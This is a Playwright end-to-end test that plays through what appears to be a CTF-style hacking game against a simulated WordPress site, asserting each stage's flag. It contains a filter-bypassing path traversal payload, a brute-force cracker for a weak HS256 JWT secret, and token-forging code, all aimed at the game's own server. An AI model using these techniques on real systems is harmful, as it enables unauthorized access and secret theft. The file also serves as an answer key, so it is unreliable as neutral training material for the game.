// A local player walks the four stages with the interface and a real request
// tool, then keeps the printed receipt. No test routes or pre-filled state.
const { chromium } = require('../../app/testdata/node_modules/playwright');
const assert = require('node:assert/strict');
const crypto = require('node:crypto');
const path = require('node:path');
const fs = require('node:fs/promises');
const url = process.argv[2];
const screenshots = process.env.CORNER_PREVIEW;

async function play(browser, width, height, gl) {
  const name = width + 'x' + height;
  const page = await browser.newPage({
    viewport: { width, height },
    reducedMotion: 'reduce',
    acceptDownloads: true,
  });
  const events = [];
  page.on('pageerror', (err) => {
    events.push(err.message);
    console.error(err.message);
  });
  page.on('request', (r) => {
    if (!r.url().startsWith(url + '/') && !r.url().startsWith('blob:') && !r.url().startsWith('data:'))
      events.push('Non-local URL ' + r.url());
  });
  page.on('response', (r) => {
    if (r.status() >= 400 && !/wp-admin|corner-admin|wp-login\.php|download\.php/.test(r.url()))
      events.push('HTTP ' + r.status() + ' ' + r.url());
  });
  page.setDefaultTimeout(12000);
  const p = (selector) => page.locator(selector);
  const web = page.frameLocator('#web'),
    view = web.frameLocator('#frame');
  const admin = page.frameLocator('#wp');
  const click = (selector) => p(selector).click();
  const act = (s) =>
    p('[data-act="' + s + '"]')
      .filter({ visible: true })
      .first()
      .click();
  const dock = (s) => click('#dock [data-open=' + s + ']');
  const stage = (s) => page.waitForSelector('body[data-stage=' + s + ']');
  const flag = () => p('#pop .flag-card code').innerText();
  async function shot(id) {
    if (!screenshots) return;
    await page.waitForTimeout(gl ? 240 : 85);
    await page.screenshot({ path: path.join(screenshots, name + '-' + id + '.jpg'), quality: 90 });
  }
  async function browse(pathname) {
    await web.locator('#path').fill(pathname);
    await web.locator('#path').press('Enter');
    await page.waitForTimeout(120);
  }
  async function dismissFlag() {
    await p('#pop .flag-card').waitFor();
    const got = await flag();
    await act('dismiss');
    await p('#pop').waitFor({ state: 'hidden' });
    return got;
  }
  async function shell(cmd) {
    await p('#cmd').fill(cmd);
    await p('#cmd').press('Enter');
    await p('#cmd:not([readonly])').waitFor({ state: 'attached' });
  }
  async function request(method, pathname, headers = '') {
    await click('[data-pc=requests]');
    await p('#try-method').selectOption(method);
    await p('#try-path').fill(pathname);
    await p('#try-headers').fill(headers);
    await click('#try-send');
    await p('#try-out').getByText(/^\d{3}/).waitFor();
    return p('#try-out').innerText();
  }
  function crackSecret(viewerToken) {
    const [head, body, sig] = viewerToken.split('.');
    const msg = head + '.' + body;
    for (let n = 0; n < 0x10000; n++) {
      const cand = 'corner-deploy-' + n.toString(16).padStart(4, '0');
      if (crypto.createHmac('sha256', cand).update(msg).digest('base64url') === sig) return cand;
    }
    throw new Error('secret not cracked');
  }
  function jwt(role, secret) {
    const b = (v) => Buffer.from(JSON.stringify(v)).toString('base64url');
    const head = b({ alg: 'HS256', typ: 'JWT' });
    const body = b({ role });
    const sig = crypto.createHmac('sha256', secret).update(head + '.' + body).digest('base64url');
    return head + '.' + body + '.' + sig;
  }
  try {
    await page.goto(url + '/desk/');
    await page.waitForSelector('[data-act=begin]:enabled');
    await page.waitForSelector('body[data-scene=' + (gl ? 'ready' : 'still') + ']');
    await page.evaluate(() => document.fonts.ready);
    await shot('intro');
    await act('begin');
    await shot('desk');
    await act('hints');
    await act('hint');
    assert.match(await p('.hint-list').innerText(), /HTML 原始碼/);
    await act('dismiss');

    // Stage 1: robots, users, then the real hidden entry.
    await click('[data-hit=monitor]');
    await shot('site');
    await browse('/robots.txt');
    assert.match(await view.locator('body').innerText(), /Disallow: \/corner-admin\//);
    await browse('/wp-json/wp/v2/users');
    assert.match(await view.locator('body').innerText(), /"slug":"owen"/);
    await shot('users');
    await browse('/corner-admin-2023/');
    assert.match(await dismissFlag(), /l3ft_th3_k3y_und3r_th3_m4t/);
    await shot('login');

    // Stage 2: the password habit.
    await view.locator('#user_login').fill('owen');
    await view.locator('#user_pass').fill('corner0815');
    await view.locator('#wp-submit').click();
    assert.match(await dismissFlag(), /y0u_s41d_y0u_w0uld_ch4ng3_1t/);
    await stage('working');

    // Stage 3: read the source, then abuse the single-pass filter.
    await click('[data-wp=admin]');
    const token = (await admin.locator('#token').innerText()).trim();
    assert.match(token, /^eyJ/);
    await shot('dashboard');
    await admin.locator('.admin-menu a[href="/wp-admin/backup"]').click();
    await admin.locator('a', { hasText: 'download.phps' }).click();
    await admin.locator('pre').waitFor();
    const source = await admin.locator('pre').innerText();
    assert.match(source, /str_replace/);
    await admin.locator('pre').evaluate(() => (location.href = '/wp-admin/backup'));
    await admin.locator('.admin-menu a[href="/wp-admin/backup"]').waitFor();
    // The link is a bare filename, so the first click misses on purpose.
    await admin.locator('tr', { hasText: 'corner.env' }).locator('a.button').click();
    await admin.locator('pre').waitFor();
    assert.match(await admin.locator('pre').innerText(), /找不到備份檔/);
    await shot('backup-404');
    const [env] = await Promise.all([
      page.waitForEvent('download'),
      admin
        .locator('body')
        .evaluate(
          () =>
            (location.href =
              '/wp-content/plugins/corner-backup/download.php?file=....//....//backups/corner.env'),
        ),
    ]);
    assert.equal(env.suggestedFilename(), 'corner.env');
    const leak = await fs.readFile(await env.path(), 'utf8');
    assert.match(leak, /corner-deploy-<4位小寫十六進位>/);
    assert.doesNotMatch(leak, /corner-deploy-7f2a/);
    assert.match(await dismissFlag(), /0nc3_1s_n3v3r_3n0ugh/);
    await shot('leak');

    // Stage 4: viewer token, offline crack the weak HS256 secret, then forge a deployer token.
    await dock('tower');
    assert.match(await request('GET', '/api/internal/status', 'Authorization: Bearer ' + token), /200/);
    await shot('status');
    const viewer = await request('POST', '/api/internal/restore', 'Authorization: Bearer ' + token);
    assert.match(viewer, /403/);
    const cracked = crackSecret(token);
    const forged = await request(
      'POST',
      '/api/internal/restore',
      'Authorization: Bearer ' + jwt('deployer', cracked) + '\nContent-Type: application/json',
    );
    assert.match(forged, /200/);
    assert.match(forged, /h0w_b0r1ng_4nd_5m411/);
    assert.match(await dismissFlag(), /h0w_b0r1ng_4nd_5m411/);
    await shot('forged');
    await stage('done');
    await dock('desk');
    await click('[data-hit=printer]');
    await act('receipt');
    const printed = await p('#flag').innerText();
    assert.match(printed, /^FLAG\{h0w_b0r1ng_4nd_5m411\}$/);
    await shot('end');
    const receipt = await Promise.all([page.waitForEvent('download'), click('[data-act=save-flag]')]);
    assert.equal(receipt[0].suggestedFilename(), 'corner-receipt.json');
    const saved = JSON.parse(await fs.readFile(await receipt[0].path(), 'utf8'));
    assert.equal(saved.flag, printed);

    // The state lives on the server, not in localStorage.
    await page.reload();
    await stage('done');
    await click('#goal');
    assert.equal(await p('#flag').innerText(), printed);
    await act('dismiss');

    // Reset clears the server side.
    await act('options');
    await act('new');
    await act('confirm-new');
    await page.waitForSelector('[data-act=begin]:enabled');
    await stage('working');
    assert.deepEqual(events, []);
    console.log('Passed', name, gl ? 'WebGL' : 'still', 'from recon to the printed receipt');
  } catch (e) {
    await shot('unexpected');
    console.error('Last visible screen', name, (await p('body').innerText()).slice(-350));
    console.error('POP', await p('#pop').evaluate((el) => [el.open, el.className, el.innerText.slice(0, 120)]));
    throw e;
  } finally {
    await page.close();
  }
}

(async () => {
  const gl = !!process.env.CORNER_GL;
  const browser = await chromium.launch({
    args: gl ? ['--enable-unsafe-swiftshader', '--use-angle=swiftshader'] : ['--disable-webgl'],
  });
  try {
    const sizes = process.argv.slice(3);
    for (const size of sizes.length ? sizes : ['1440x900', '390x844']) {
      const [w, h] = size.split('x').map(Number);
      await play(browser, w, h, gl);
    }
  } finally {
    await browser.close();
  }
})().catch((err) => {
  console.error(err);
  process.exitCode = 1;
});
